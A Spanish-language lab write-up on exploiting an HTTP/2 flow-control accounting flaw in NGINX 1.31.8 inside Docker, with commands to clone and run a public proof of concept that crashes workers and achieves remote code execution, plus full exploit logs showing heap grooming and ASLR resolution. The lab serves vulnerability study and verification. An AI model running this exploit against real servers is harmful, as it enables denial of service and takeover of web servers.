# NGINX2ROOT: explotación de una vulnerabilidad en NGINX 1.31.8

### Material audiovisual y antecedentes del laboratorio

- **Laboratorio actual — Explotación de la vulnerabilidad:**
  [Ver video en YouTube](https://www.youtube.com/live/A7xHKYqWCMM)

- **Laboratorio anterior — Análisis y laboratorio de seguridad:**
  [Acceder al repositorio](https://github.com/kcnrtfm/NGINX2ROOT-Vulnerabilidad-cr-tica)

## Introducción

El presente laboratorio tiene como objetivo estudiar una vulnerabilidad en NGINX 1.31.8 asociada con la gestión del control de flujo del protocolo HTTP/2, analizando sus consecuencias sobre la estabilidad del servicio, la integridad de la memoria y la posibilidad de ejecución remota de código (RCE).

HTTP/2 implementa mecanismos de control de flujo que permiten regular la cantidad de datos transmitidos entre un cliente y un servidor, tanto a nivel de conexión como de flujos individuales (*streams*). Estos mecanismos requieren que el servidor mantenga estructuras internas que contabilicen y administren las ventanas de transmisión.

La vulnerabilidad estudiada se origina en un error de contabilización durante la liberación de recursos asociados a estos flujos. Bajo determinadas condiciones, este error puede producir inconsistencias en los valores utilizados para administrar las ventanas de transmisión, afectando posteriormente operaciones internas de copia de memoria.

El laboratorio aborda dos manifestaciones de esta vulnerabilidad: la caída de un proceso worker de NGINX mediante un fallo de segmentación (SIGSEGV) y la ejecución remota de código como consecuencia de la corrupción de memoria.

Desde el punto de vista técnico, el escenario permite abordar conceptos relacionados con HTTP/2, TLS, control de flujo, aritmética de enteros, gestión de memoria dinámica, ASLR y funcionamiento de los procesos worker de NGINX.

El entorno se basa en contenedores Docker que ejecutan una imagen de producción de NGINX sin modificaciones en su código fuente. Esto permite estudiar el comportamiento de la vulnerabilidad sobre una implementación real del servidor, dentro de un entorno controlado, aislado y reproducible.

El funcionamiento de esta vulnerabilidad, sus fundamentos técnicos y su relación con los mecanismos de control de flujo de HTTP/2 ya fueron abordados en un laboratorio anterior, cuya documentación se encuentra disponible en el repositorio [NGINX2ROOT – Vulnerabilidad crítica](https://github.com/kcnrtfm/NGINX2ROOT-Vulnerabilidad-cr-tica). El presente laboratorio da continuidad a ese trabajo, profundizando en las consecuencias de la vulnerabilidad y su impacto sobre la seguridad del servidor.

## Funcionamiento de la vulnerabilidad

- El cliente establece una conexión HTTPS con NGINX utilizando el protocolo HTTP/2.
- HTTP/2 implementa un mecanismo de control de flujo basado en ventanas, que determinan cuántos bytes pueden transmitirse antes de requerir una actualización del espacio disponible.
- Estas ventanas existen tanto a nivel de conexión como de stream (cada flujo de comunicación independiente dentro de una misma conexión HTTP/2).
- NGINX mantiene una contabilidad interna del tamaño de estas ventanas, actualizando sus valores a medida que se transmiten datos.
- Un error en el mecanismo de limpieza de los streams provoca que NGINX contabilice incorrectamente el espacio disponible en las ventanas de control de flujo.
- Esta inconsistencia genera una discrepancia entre los valores internos que NGINX utiliza para gestionar las transferencias y el estado real de los datos.
- Los valores incorrectos pueden propagarse hasta las operaciones de copia de memoria, provocando accesos fuera de los límites de los búferes asignados.
- La corrupción de memoria resultante puede provocar un fallo de segmentación (`SIGSEGV`) en el proceso worker de NGINX, causando su terminación inesperada.
- Bajo determinadas condiciones, esta corrupción de memoria también puede permitir la ejecución remota de código (RCE) en el servidor vulnerable.

### Relación entre el volumen de tráfico y la vulnerabilidad

El error de contabilización de las ventanas de control de flujo y sus consecuencias sobre la memoria son fenómenos distintos. La detección de una inconsistencia no implica necesariamente la caída de un proceso ni la ejecución de código. Las pruebas de concepto documentadas por Rapid7 emplean un volumen considerable de tráfico para reproducir consecuencias posteriores al error inicial.

Los volúmenes registrados corresponden a las condiciones experimentales de cada prueba y no deben interpretarse como umbrales universales de la vulnerabilidad. La referencia original tampoco establece un volumen mínimo general aplicable a todas las configuraciones de NGINX. Desde la perspectiva del análisis de seguridad, conviene distinguir entre la evidencia del error de contabilización, la evidencia de corrupción de memoria y la confirmación independiente de sus consecuencias.

## Requisitos del entorno

Además de Docker, el documento establece requisitos específicos del entorno del sistema anfitrión:
- Linux nativo con arquitectura x86-64.
- CPU con soporte para avx512f y avx512vl.
- CPython 3.10 de 64 bits, vinculado con OpenSSL 3.
- OpenSSL 3 y sus bibliotecas de desarrollo.
- Compilador de C.
- curl con soporte para HTTP/2.
- pip 22.3 o superior.

### Características del entorno de laboratorio

La siguiente salida corresponde al sistema anfitrión utilizado en el laboratorio:

```
$ uname -sm
lscpu | grep -E 'Architecture|Model name|CPU\(s\)'
grep -m1 -oE 'avx512f|avx512vl' /proc/cpuinfo
docker --version
Linux x86_64
CPU(s):                                   2
Lista de la(s) CPU(s) en línea:           0,1
CPU(s) del nodo NUMA 0:                   0,1
Docker version 20.10.24+dfsg1, build 297e128

```

En la salida no aparecen las extensiones `avx512f` ni `avx512vl`. Por lo tanto, el entorno mostrado no acredita el cumplimiento de los requisitos de CPU establecidos para la prueba de RCE.

La salida muestra dos CPU lógicas disponibles. La documentación de referencia no establece una cantidad mínima de CPU.

## Laboratorio de explotación

### Contenedor NGINX 1.31.8

Clonar repostorio.

```
cd ~
git clone https://github.com/kcnrtfm/nginx2root-explotacion-vulnerabilidad.git
cd nginx2root-explotacion-vulnerabilidad
```

Desplegar.

```
docker compose up -d
```

### Repositorio CVE-2026-123007

```
cd ~
git clone https://github.com/sfewer-r7/CVE-2026-123007.git
cd CVE-2026-123007
```

### Prueba de concepto del error de contabilización y del fallo del proceso

Esta prueba de concepto tiene como objetivo demostrar un error en la contabilidad interna de las ventanas de control de flujo de HTTP/2 en NGINX.

La prueba consta de dos etapas. La primera confirma la existencia del error de contabilidad. La segunda amplifica sus efectos hasta provocar un fallo de segmentación (`SIGSEGV`) en uno de los procesos worker de NGINX.

La finalización abrupta de la conexión no constituye por sí sola evidencia suficiente de la vulnerabilidad. El fallo debe confirmarse mediante los registros de NGINX, verificando que un proceso worker terminó con la señal 11.

La prueba completa genera aproximadamente 60 GiB de tráfico de aplicación. Este volumen es necesario para provocar el fallo del proceso, no para demostrar el error inicial de contabilidad.

Esta prueba demuestra corrupción de memoria y caída de un proceso worker, pero no demuestra ejecución remota de código (RCE).

Se utiliza un contenedor para ejecutar el script en un entorno controlado, utilizando una imagen con Python 3.10 y OpenSSL 3. Esto permite aislar las dependencias, evitar conflictos con el sistema anfitrión y facilitar la reproducibilidad de la prueba.

```
docker run --rm -it \
    --network host \
    -v "$PWD:/app" \
    -w /app \
    python:3.10-slim-bookworm \
    sh -c 'python3.10 -u simple-trigger-poc.py https://127.0.0.1:19443/'
```

Salida:

```
cleanup over-credit confirmed; starting signed-window crash amplifier
Nginx worker crashed in the signed-window memcpy consumer
```

- `cleanup over-credit confirmed; starting signed-window crash amplifier`: se confirmó el error de contabilidad. NGINX, durante la limpieza de un stream HTTP/2, restituyó más crédito del que correspondía a la ventana de control de flujo. A partir de ese momento, la prueba comienza a amplificar los efectos del error.

- `Nginx worker crashed in the signed-window memcpy consumer`: la prueba detectó la caída del proceso worker de NGINX, atribuida a una operación de copia de memoria (`memcpy`) afectada por el valor incorrecto de la ventana de control de flujo.

El primer mensaje confirma el error lógico. El segundo indica su consecuencia sobre el proceso de NGINX.

Según el documento, la caída debe corroborarse en los logs de NGINX mediante la presencia de un `SIGSEGV` (señal 11), ya que el script deduce el fallo a partir del cierre de la conexión.

```
docker logs rapid7-nginx-h2-vendor | grep signal
...
2026/12/01 21:54:16 [alert] 1#1: worker process 8 exited on signal 11
```

### Prueba de concepto de ejecución remota de código (RCE)

#### Compilación del componente `streamer`

`streamer` es un programa auxiliar escrito en C (`exploit/streamer.c`) utilizado por la prueba de ejecución remota de código (RCE).

Su función es gestionar la generación y transmisión masiva de tráfico cifrado mediante TLS, utilizando OpenSSL directamente, con mayor eficiencia que Python.

Instalación de las dependencias:

```
sudo apt install gcc libssl-dev
```

Compilación:

```
cc -O2 -Wall -Wextra -Werror exploit/streamer.c -lcrypto -o exploit/streamer
```

#### Ejecución de la prueba

Para comprobar que la vulnerabilidad permite la ejecución remota de código (RCE), se utiliza como prueba la creación de un archivo marcador llamado `rapid7-nginx-h2-proof-01` dentro del directorio `/tmp` del contenedor donde se ejecuta NGINX.

La prueba consiste en verificar que dicho archivo no existe antes de ejecutar el exploit y comprobar posteriormente que ha sido creado. De esta manera, se obtiene una evidencia independiente de que el servidor vulnerable ha ejecutado un comando enviado por el cliente.

Antes de ejecutar la prueba, se verifica el contenido del directorio `/tmp`:

```text
$ docker exec rapid7-nginx-h2-vendor ls -l /tmp
total 8
-rw-r--r-- 1 root root 1151 Dec  1 21:49 nginx-h2.crt
-rw------- 1 root root 1708 Dec  1 21:49 nginx-h2.key
```

Esta salida muestra únicamente el certificado TLS y la clave privada generados al crear el contenedor. El archivo marcador todavía no existe.

Es importante distinguir entre provocar un fallo en el proceso y conseguir la ejecución remota de código. Un fallo de segmentación, un mensaje de éxito del exploit o su código de salida no constituyen por sí mismos evidencia suficiente de RCE.

La prueba de concepto requiere transferir aproximadamente 119,02 GiB de datos y utiliza 16 conexiones auxiliares. Durante este proceso se explota el error de contabilización de las ventanas de control de flujo de HTTP/2, cuya propagación permite provocar una corrupción de memoria y, bajo determinadas condiciones, ejecutar código arbitrario.

El éxito de la explotación depende del estado de la memoria dinámica (heap) del proceso worker, de las características de la conexión y de la actividad previa del servidor. Por este motivo, la presencia de la vulnerabilidad no garantiza necesariamente que la ejecución remota de código sea exitosa.

```
docker run --rm -it \
  --network host \
  -v "$PWD:/app" \
  -w /app \
  python:3.10-slim-bookworm \
  sh -c 'pip install cryptography && \
    python3 exploit/exploit.py \
      --target https://127.0.0.1:19443 \
      --profile golden-nginx-1.31.8-debian13-amd64 \
      --cmd "touch /tmp/rapid7-nginx-h2-proof-01"'
```

No se requiere ningún script especial de verificación. El nombre del perfil conserva la denominación `golden` por razones históricas. Todos los archivos del perfil y los módulos necesarios para su ejecución se encuentran en el directorio `exploit/`. Se puede añadir el parámetro `--verbose` al comando del exploit para obtener información detallada de diagnóstico.

A continuación, se muestra la salida de ejemplo de la validación original realizada el 6 de noviembre de 2026, incluida en la documentación de referencia; no corresponde al registro local de ejecución. Las direcciones de memoria y los tiempos de ejecución variarán entre cada intento.

```
17:38:27 INFO starting exploit: target=https://127.0.0.1:19443 profile=golden-nginx-1.31.8-debian13-amd64 candidate_profiles=1 command_bytes=35
17:38:27 INFO TLS connected: version=TLSv1.3 cipher=TLS_AES_256_GCM_SHA384 ALPN=h2
17:38:27 INFO starting in-band HTTP/2 target profiling and window setup
17:38:28 INFO runtime HTTP profile: resource=896 initial=2 probes + 71 full + 127 ranged bytes max_concurrent=128 candidates=golden-nginx-1.31.8-debian13-amd64
17:38:28 INFO initial HTTP/2 connection window exhausted
17:38:28 INFO triggering cleanup accounting bug: bootstrap_bytes=7340032 TLS_KeyUpdates=262144
17:38:50 INFO vulnerable cleanup observed: target streams reset after public-byte release
17:38:50 INFO final TLS key synchronized; bulk window schedule can begin
17:38:50 INFO sending fixed flood-budget carrier: 15.00 GiB plaintext
17:38:54 INFO fixed carrier progress: 7% (1.00 GiB sent)
17:38:57 INFO fixed carrier progress: 13% (2.00 GiB sent)
17:39:01 INFO fixed carrier progress: 20% (3.00 GiB sent)
17:39:05 INFO fixed carrier progress: 27% (4.00 GiB sent)
17:39:08 INFO fixed carrier progress: 33% (5.00 GiB sent)
17:39:12 INFO fixed carrier progress: 40% (6.00 GiB sent)
17:39:16 INFO fixed carrier progress: 47% (7.00 GiB sent)
17:39:19 INFO fixed carrier progress: 53% (8.00 GiB sent)
17:39:23 INFO fixed carrier progress: 60% (9.00 GiB sent)
17:39:27 INFO fixed carrier progress: 67% (10.00 GiB sent)
17:39:30 INFO fixed carrier progress: 73% (11.00 GiB sent)
17:39:33 INFO fixed carrier progress: 80% (12.00 GiB sent)
17:39:36 INFO fixed carrier progress: 87% (13.00 GiB sent)
17:39:40 INFO fixed carrier progress: 93% (14.00 GiB sent)
17:39:43 INFO fixed carrier progress: 100% (15.00 GiB sent)
17:39:43 INFO fixed carrier complete: 15.00 GiB in 51.99s
17:39:43 INFO replaying 8589934593 legal WINDOW_UPDATE frames across 96 owners
17:39:53 INFO WINDOW_UPDATE replay: 9% (9/96 tranches)
17:40:02 INFO WINDOW_UPDATE replay: 19% (18/96 tranches)
17:40:10 INFO WINDOW_UPDATE replay: 28% (27/96 tranches)
17:40:19 INFO WINDOW_UPDATE replay: 38% (36/96 tranches)
17:40:27 INFO WINDOW_UPDATE replay: 47% (45/96 tranches)
17:40:36 INFO WINDOW_UPDATE replay: 56% (54/96 tranches)
17:40:45 INFO WINDOW_UPDATE replay: 66% (63/96 tranches)
17:40:54 INFO WINDOW_UPDATE replay: 75% (72/96 tranches)
17:41:03 INFO WINDOW_UPDATE replay: 84% (81/96 tranches)
17:41:13 INFO WINDOW_UPDATE replay: 94% (90/96 tranches)
17:41:19 INFO WINDOW_UPDATE replay: 100% (96/96 tranches)
17:41:19 INFO wrapped flow-control distance reached; tailored increment=0x7fffc0d5
17:41:19 INFO opening 16 auxiliary allocator connections
17:41:23 INFO auxiliary connections ready: 16
17:41:23 INFO preparing profiled heap layout and reclaim candidates
17:41:27 INFO profiled B/C heap layout is ready
17:41:28 INFO heap source and overwrite target allocated; triggering copy
17:41:29 INFO captured 14393-byte memory disclosure; resolving ASLR
17:41:30 INFO ASLR resolved: profile=golden-nginx-1.31.8-debian13-amd64 H=0x58b6868bd3a0 nginx=0x58b6713b3840 libc=0x7402c4eaa000
17:41:30 INFO B-free barrier observed; releasing 16 reclaim candidates
17:41:30 INFO reclaim completed; dispatching C cleanup callback
17:41:34 INFO address-directed libc symbols resolved in-band: libc=0x7402c4eaa000 system=0x7402c4efd090
17:41:34 INFO late target-owned execution record installed; releasing final response byte
17:41:36 INFO payload dispatched in 189.35s: H=0x58b6868bd3a0 nginx=0x58b6713b3840 libc=0x7402c4eaa000 profile=golden-nginx-1.31.8-debian13-amd64 plaintext=119.02 GiB auxiliaries=16; use an external command oracle to confirm execution
```

#### Verificación de los resultados

Archivos existentes en el servidor después de la prueba:

```
$ docker exec rapid7-nginx-h2-vendor ls /tmp
nginx-h2.crt
nginx-h2.key
rapid7-nginx-h2-proof-01
```

Identificación de los procesos de NGINX y de sus usuarios y grupos:

```
docker top rapid7-nginx-h2-vendor -eo pid,user,uid,group,gid,args
```

Salida:

```
PID   USER  UID  GROUP    GID  COMMAND
890   root  0    root     0    nginx: master process nginx -g daemon off;
939   sshd  101  crontab  101  nginx: worker process
1143  sshd  101  crontab  101  nginx: worker process
1254  sshd  101  crontab  101  nginx: worker process
1634  sshd  101  crontab  101
```

Los nombres `sshd` y `crontab` corresponden a la resolución de los identificadores numéricos en el sistema anfitrión, no necesariamente a los nombres de usuario y grupo dentro del contenedor. Los procesos worker se ejecutan con UID y GID 101.

Información del archivo generado:

```
docker exec rapid7-nginx-h2-vendor stat -c '%u:%g %a %n' \
  /tmp/rapid7-nginx-h2-proof-01
```

Salida:

```
101:101 644 /tmp/rapid7-nginx-h2-proof-01
```

- **101:101:** UID y GID del propietario del archivo, correspondientes al usuario bajo el cual se ejecuta el proceso worker de NGINX.
- **644:** permisos del archivo. Lectura y escritura para el propietario, y solo lectura para el grupo y otros usuarios.
- **/tmp/rapid7-nginx-h2-proof-01:** ruta del archivo creado mediante la ejecución remota del comando.

Dado que el archivo no existía antes de la prueba, su creación constituye una **evidencia independiente de que se ha conseguido la ejecución remota de código (RCE) con los privilegios del proceso worker de NGINX**, sin necesidad de confiar en los mensajes generados por el propio exploit. 
